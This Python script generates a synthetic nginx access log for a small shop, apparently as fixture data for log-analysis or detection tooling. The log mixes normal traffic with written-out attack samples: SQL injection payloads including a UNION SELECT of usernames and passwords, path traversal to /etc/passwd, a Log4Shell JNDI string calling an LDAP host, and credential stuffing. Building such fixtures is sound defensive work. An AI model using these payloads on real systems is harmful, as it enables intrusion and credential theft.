"""Generate examples/access.log: one synthetic day-slice of a small shop's nginx log.

All IPs are from the RFC 5737 documentation ranges or private space. Deterministic (seed 7).
"""
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

rng = random.Random(7)
T0 = datetime(2026, 12, 10, 9, 0, 0, tzinfo=timezone(timedelta(hours=5, minutes=30)))
BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
PAGES = ["/", "/products", "/products/42", "/products/7", "/cart", "/search?q=shoes",
         "/search?q=red+kurta", "/static/app.js", "/static/site.css", "/about", "/contact"]
rows = []


def add(ts, ip, method, target, status, size=512, ua=BROWSER, ref="-"):
    rows.append((ts, f'{ip} - - [{ts:%d/%b/%Y:%H:%M:%S %z}] "{method} {target} HTTP/1.1" '
                     f'{status} {size} "{ref}" "{ua}"'))


# normal shoppers across two hours
for _ in range(900):
    ts = T0 + timedelta(seconds=rng.randint(0, 7200))
    ip = f"10.20.{rng.randint(0, 3)}.{rng.randint(2, 250)}"
    page = rng.choice(PAGES)
    add(ts, ip, "GET", page, rng.choices([200, 304, 404], [90, 8, 2])[0], rng.randint(300, 40000))
# normal logins, a few typos
for _ in range(40):
    ts = T0 + timedelta(seconds=rng.randint(0, 7200))
    add(ts, f"10.20.1.{rng.randint(2, 250)}", "POST", "/login", rng.choices([302, 401], [85, 15])[0], 120)
# our own uptime checker (allowlisted in examples/allowlist.txt): hits a probe-like path
for m in range(0, 120, 5):
    add(T0 + timedelta(minutes=m), "10.0.0.5", "GET", "/server-status", 200, 900, ua="uptime-checker/1.0")
# 1. content-discovery scanner
words = ["admin", "backup", "old", "test", "dev", "api", "config", "uploads", "tmp", "private",
         "db", "logs", "cgi-bin", "staging", "v1", "v2", "internal", "assets", "data", "export",
         "include", "lib", "secret", "debug", "install", "setup", "shop", "user", "files", "img"]
t = T0 + timedelta(minutes=20)
for w in words + [w + ".php" for w in words[:12]]:
    t += timedelta(seconds=rng.randint(2, 8))
    add(t, "203.0.113.50", "GET", f"/{w}/", 404, 150, ua="Mozilla/5.0 (compatible)")
add(t + timedelta(seconds=3), "203.0.113.50", "GET", "/.env", 404, 150, ua="Mozilla/5.0 (compatible)")
add(t + timedelta(seconds=5), "203.0.113.50", "GET", "/.git/config", 200, 300, ua="Mozilla/5.0 (compatible)")
# 2. SQL injection with sqlmap, one payload answered 200 with a large body
t = T0 + timedelta(minutes=45)
for p in ["/products?id=42%27", "/products?id=42%20AND%20SLEEP(5)",
          "/products?id=42%27%20OR%20%271%27%3D%271",
          "/products?id=-1%20UNION%20ALL%20SELECT%20username,password%20FROM%20users--",
          "/products?id=42%20AND%201%3D(SELECT%20%40%40version)"]:
    t += timedelta(seconds=4)
    status, size = (200, 48211) if "UNION" in p else (500, 230)
    add(t, "198.51.100.23", "GET", p, status, size, ua="sqlmap/1.8.2#stable (https://sqlmap.org)")
# 3. path traversal, double-encoded, blocked
t = T0 + timedelta(minutes=61)
for p in ["/download?file=..%2f..%2f..%2fetc%2fpasswd", "/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd",
          "/static/..%5c..%5cwindows%5cwin.ini"]:
    t += timedelta(seconds=2)
    add(t, "192.0.2.77", "GET", p, 403, 140, ua="curl/8.5.0")
# 4. Log4Shell probe in the user agent
add(T0 + timedelta(minutes=70), "192.0.2.200", "GET", "/", 200, 5120, ua="${jndi:ldap://192.0.2.200:1389/a}")
# 5. single-IP credential stuffing, two logins accepted
t = T0 + timedelta(minutes=80)
for k in range(60):
    t += timedelta(seconds=3)
    add(t, "198.51.100.99", "POST", "/login", 302 if k in (17, 44) else 401, 120, ua="python-requests/2.32.3")
# 6. distributed stuffing: 25 IPs x 3 attempts, all rejected
t = T0 + timedelta(minutes=95)
for k in range(75):
    add(t + timedelta(seconds=k * 3), f"203.0.113.{100 + k % 25}", "POST", "/api/v1/login", 401, 90,
        ua="okhttp/4.12.0")
# 7. a deploy goes wrong: 5xx spike for one minute
t = T0 + timedelta(minutes=105)
for k in range(40):
    add(t + timedelta(seconds=k), f"10.20.2.{rng.randint(2, 250)}", "GET", rng.choice(PAGES), 502, 160)

rows.sort(key=lambda r: r[0])
out = Path(__file__).with_name("access.log")
out.write_text("\n".join(r[1] for r in rows) + "\nGARBAGE: TLS handshake bytes sent to port 80\n", encoding="utf-8")
Path(__file__).with_name("allowlist.txt").write_text("# our uptime checker\n10.0.0.5\n", encoding="utf-8")
print(f"wrote {len(rows) + 1} lines to {out}")
